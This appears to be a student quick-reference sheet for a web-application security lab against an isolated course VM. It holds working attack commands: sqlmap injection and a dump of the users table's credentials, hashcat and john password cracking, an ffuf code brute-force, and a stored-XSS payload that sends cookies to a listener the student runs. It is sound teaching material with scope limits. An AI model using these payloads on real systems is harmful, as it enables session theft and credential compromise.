---
id: LAB-05-QUICK
title: LAB-05 Quick Reference
type: lab-quick-reference
status: in-review
version: "0.9.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-17
tags: [lab-05, web-application, failsafe, quick-reference]
lab: LAB-05
modules: [M13, M14]
---

# LAB-05 — Student Quick Reference

## Environment

```text
Source:             bare-metal Kali workstation
Recommended source: 10.10.9.1/24
Target:             LAB-05 Debian web VM
Target address:     10.10.9.10/24
Application:        http://10.10.9.10:8080/
API base path:      http://10.10.9.10:8080/api
Gateway/DNS:        none on the lab segment
Interface name:     deployment-variable
```

> [!danger] Authorized range only
> Use these commands only inside LAB-05 during approved course activity. Do not test public websites, third-party services, classroom infrastructure, or any system outside the assigned lab.

## 1. Source and Health Check

```bash
export LAB05_ROOT="$HOME/CODEC-LAB05"
export APP="http://10.10.9.10:8080"
export API="$APP/api"
mkdir -p "$LAB05_ROOT"/{notes,requests,outputs,capture,screenshots}
cd "$LAB05_ROOT"
```

```bash
date -Is | tee notes/source-state.txt
ip -brief address | tee -a notes/source-state.txt
ip route get 10.10.9.10 | tee -a notes/source-state.txt
curl -i "$API/health" | tee outputs/failsafe-health.txt
```

Stop if your route to `10.10.9.10` does not use the approved host-only path.

## 2. Application Use

- Use only dummy data.
- Create lab accounts only for this exercise.
- Do not enter real passwords, real personal data, or production secrets.
- Do not request seed credentials or answer keys.
- Record evidence in the workspace directed by the instructor for M13 or M14.


## M13 Enumeration Quick Checks

Use these checks during M13 before any vulnerability testing:

```bash
ip route get 10.10.9.10 | tee outputs/route-to-lab05.txt
curl -i "$API/health" | tee outputs/healthcheck.txt
nmap -n -Pn -sT --reason -p 80,443,8080,4000,3306 10.10.9.10 | tee outputs/lab05-service-check.txt
whatweb -a 3 "$APP" | tee outputs/whatweb-app.txt
```

Burp target scope for M13:

```text
http://10.10.9.10:8080
```

M13 output is a handoff packet for M14. Include route, health, service, technology, Burp flow, endpoint, input, session, and unresolved-assumption notes. Do not include seed credentials, answer keys, or vulnerability claims that have not been validated in M14.

## 3. SQL Injection Quick Commands

Manual indicator:

```bash
curl -s -X POST "$API/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"x'\''","password":"x"}' \
  | tee outputs/sqli-login-indicator.json
```

sqlmap confirmation:

```bash
sqlmap -u "$API/login" --method=POST \
  --headers="Content-Type: application/json" \
  --data='{"username":"probe*","password":"x"}' \
  --dbms=mysql --batch --ignore-code=401 \
  | tee outputs/sqli-sqlmap-detect.txt
```

Instructor-directed dump:

```bash
sqlmap -u "$API/login" --method=POST --headers="Content-Type: application/json" \
  --data='{"username":"probe*","password":"x"}' \
  --dbms=mysql --batch --ignore-code=401 \
  -D failsafe -T users -C username,password --dump \
  | tee outputs/sqli-users-dump.txt
```

## 4. Hash Cracking Quick Commands

Place only exercise-derived hashes into `outputs/hashes.txt`.

```bash
hashcat -m 0 -a 0 outputs/hashes.txt /usr/share/wordlists/rockyou.txt \
  | tee outputs/hashcat-run.txt
hashcat -m 0 outputs/hashes.txt --show | tee outputs/hashcat-show.txt
```

Alternative:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt outputs/hashes.txt \
  | tee outputs/john-run.txt
john --show --format=raw-md5 outputs/hashes.txt | tee outputs/john-show.txt
```

## 5. Local XSS Capture

Start the local listener on Kali:

```bash
cd "$LAB05_ROOT/capture"
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs, unquote

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        values = parse_qs(parsed.query)
        print("[request]", self.client_address[0], self.path, flush=True)
        if "c" in values:
            print("[captured-cookie]", unquote(values["c"][0]), flush=True)
        self.send_response(204)
        self.end_headers()
    def log_message(self, fmt, *args):
        return

print("Listening on http://0.0.0.0:8000/", flush=True)
HTTPServer(("0.0.0.0", 8000), Handler).serve_forever()
PY
```

Test stored XSS with local callback:

```html
<img src=x onerror="new Image().src='http://10.10.9.1:8000/c?c='+encodeURIComponent(document.cookie)">
```

> [!warning] No public callback service
> Public callback services may be discussed as examples, but do not use them for the LAB-05 hands-on activity.

## 6. IDOR Quick Commands

Capture your own authorization token from a valid lab request or login response.

```bash
export TOKEN='<YOUR_OWN_LAB_TOKEN>'
seq -w 100000 100999 > outputs/codes.txt

ffuf -u "$API/redeem" -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"FUZZ"}' \
  -w outputs/codes.txt \
  -fr "Invalid code" \
  -o outputs/idor-ffuf.json
```

Review any successful result manually. Successful redemption changes application state by copying an item into your vault.

## 7. Concept-Only Topics

M14 also covers these vulnerability families conceptually:

- command injection;
- insecure file upload;
- attacking authentication; and
- XXE.

FailSafe does not implement command injection, file upload, or XXE hands-on paths. Do not attempt unsupported probes.

## 8. Stop Conditions

Stop and ask for instructor direction for:

- unexpected route, interface, host, or target;
- public callback or public target use;
- destructive SQL option;
- database shell or operating-system shell option;
- broad brute force or password spraying;
- target instability or application corruption;
- real credentials or real personal data; or
- unclear scope.

## 9. Finding Note Format

```text
Finding:
Affected function:
Request / input used:
Observed result:
Confirmed impact:
Limitations:
Remediation:
Evidence file(s):
Cleanup / reset state:
```
